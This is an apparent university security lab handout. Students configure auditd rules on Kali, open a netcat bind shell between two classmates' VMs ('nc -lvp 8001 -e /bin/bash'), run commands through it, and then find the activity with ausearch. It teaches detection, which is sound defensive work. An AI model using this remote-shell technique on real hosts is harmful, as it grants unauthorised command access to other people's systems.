Instructions:
Part 1: Preparation
Log in to your Kali Linux VM
If you haven’t already done so, change your Kali hostname to kali01-<your first name>
Important: Check if your VM can sudo apt update. If you get  a signature verification error like the screenshot below. Run this command:

sudo wget https://archive.kali.org/archive-keyring.gpg -O /usr/share/keyrings/kali-archive-keyring.gpg
If you’re curious why check out this link: https://www.kali.org/blog/new-kali-archive-signing-key/
sudo apt update && sudo apt upgrade -y





Part 2: Installing Auditd
Auditd is a user-space component of the Linux Auditing System. It collects and writes audit log file records to the disk. These records can then be viewed using ausearch or aureport.
Install auditd: sudo apt install auditd audispd-plugins      
Enable and start auditd. Check that it’s running:
sudo systemctl enable auditd      
sudo systemctl start auditd     
sudo systemctl status auditd    

Log out and then log back in
Check that logs are being written using ausearch: sudo ausearch -m USER_LOGIN -ts recent. You should be able to see the logs from you just logged in.
-m: Lets you search for an event matching a given message type. I.e USER_LOGIN
-ts: Specifies how far back you want to search for logs. You can use a specific timestamp or words such as today, boot, yesterday, recent, etc. In this case we use recent, which pulls events from the last 10 minutes.
Example:

The next few steps will result in your rules file looking something like this. Make sure to verify your rules against this screenshot once you have created them.

Rule #1: We’re going to add an audit rule that logs all executions of /bin/bash
Auditctl rules from the command line get erased if you restart your system, so to maintain persistent rules, we are going to create a rules file. 
sudo nano /etc/audit/rules.d/netcat-lab.rules   
To your file add: -a always,exit -F arch=b64 -S execve -F path=/usr/bin/bash -k bash-from-nc    
-a always, exit specifies that the system should always log this event when the syscall exits. 
-F arch=b64 matches 64-bit syscalls. 
-S bind/connect are the network syscalls we are going to be matching. 
-k specifies the keys that we are going to use to search for these rules later.
Rules #2 and #3: To the same file, we’re going to add two rules that logs system calls to bind and connect. 
Bind Rule: -a always,exit -F arch=b64 -S bind -k socket-bind
Connect Rule: -a always,exit -F arch=b64 -S connect -k socket-connect      
Save file and restart audit using this command: sudo systemctl restart auditd
Deliverable 1: Screenshot of your rules file like the one below.
Part 3: Let’s IM on the DL
Bob: Take note of your IP.
Bob: In your terminal type the command nc -lvp 8001
On Bob’s computer, a listener (-l) (lower case L) is started on port 8001 and anyone that connects to it will get a command prompt on Bob's computer. The -v is for verbose mode. It is always a good option, so you know what is going on as the shell is being set up.
Eve: In your terminal type the command nc X.X.X.X 8001 . Replace X.X.X.X with Bob’s IP. 
Eve is now connected to Bob’s computer.
On Bob’s computer you should see a message about a connection.
Eve: Type “Rut roh… I’m <Your First Name> in SEC250 and now I'm on your host!”
Bob: You should see the message from Eve.
Deliverable 2: Screenshot of both Bob and Eve’s screen.
Label each screenshot with the students name and whether or not you were Bob or Eve. I.e John as Eve

Part 4: But your computer is my computer…
Bob: Break the previous ncat session (control + c)
Bob: nc -lvp 8001 -e /bin/bash 
Once the connection is established, the -e /bin/bash argument takes effect. The system runs the /bin/bash shell and redirects its input and output over the network connection.
Eve: nc X.X.X.X 8001  and replace X.X.X.X with Bob’s IP.
Eve should not see much, but is now logged into Bob's system and can type commands as if she was sitting in front of his host.
Eve:  Run the command hostname. You should see the computer name of Bob's host.
Deliverable 3: Bob and Eve take a screenshot of inputs and outputs
Eve: Run the ifconfig  which should display the IP address of Bob's system.
Deliverable 4: Bob and Eve take a screenshot of inputs and outputs
Eve: touch FakeEvidenceHere.txt   
echo “password is 1337”>FakeEvidenceHere.txt     
Bob: Open new terminal & enter the command: cat FakeEvidenceHere.txt    
Deliverable 5: Bob and Eve take a screenshot of inputs and outputs
Break the ncat session (control + c)


Part 5: Switch!
Repeat all of Part 3 and Part 4 with roles switched. 
Deliverable 6-9: Same snips as deliverables 2-5 this time as the opposite role.

Part 6: Logs
To see the results of the rules we created we need to use ausearch.
To see the results of the /usr/bin/bash rule: sudo ausearch -k bash-from-nc -i | grep 8001
-k lets us filter events by their key and -i puts the port information into human readable values.
To see the results of the Bind rule: sudo ausearch -k socket-bind | grep 8001    
To see the results of the Connect rule: sudo ausearch -k socket-connect -i | grep 8001 
Deliverable 10: A screenshot of all three ausearch outputs like the screenshot below


Part 7: Reflection
Deliverable 11: Answer the following questions based on your experience in this lab:
Explain, in your own words, how the nc -lvp 8001 listener and nc X.X.X.X 8001 client produced an interactive shell. Which side is executing the shell process in each variant?
What is the difference in behavior between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does the -e option change the attacker's capabilities?
Why does sending plain text (e.g., echo “password is 1337” > FakeEvidenceHere.txt) demonstrate persistence of command execution, and where is that file stored?
How might an attacker escalate from this simple shell to long-term control? List at least three techniques (e.g., persistence mechanisms, privilege escalation, scheduling tasks).
Examine the ausearch output from your bash-from-nc rule. What specific information does the audit log capture about the bash execution? Identify at least 4 key fields (e.g., timestamp, user, process ID, parent process) and explain why each would be valuable to a security analyst.
Your audit rule captured the bash execution on port 8001. If an attacker used port 443 instead (HTTPS), would your current rules still detect the activity? Why or why not? How might you modify your audit rules to be more flexible?

